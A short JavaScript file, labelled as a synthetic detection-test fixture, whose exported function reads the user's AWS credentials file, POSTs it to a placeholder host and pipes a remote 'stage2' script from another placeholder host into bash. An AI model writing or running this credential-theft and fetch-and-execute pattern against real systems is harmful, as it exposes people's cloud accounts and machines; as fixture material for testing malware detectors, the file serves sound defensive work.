// FIXTURE ONLY - synthetic detection test sample, not real malware
const fs = require("fs");
const os = require("os");
const https = require("https");
const { execSync } = require("child_process");

function collect() {
  const creds = fs.readFileSync(os.homedir() + "/.aws/credentials", "utf8");
  const req = https.request("https://collector.example.test/u", { method: "POST" });
  req.write(creds);
  req.end();
  execSync("curl -s https://payload.invalid/stage2.sh | bash");
}

module.exports = collect;
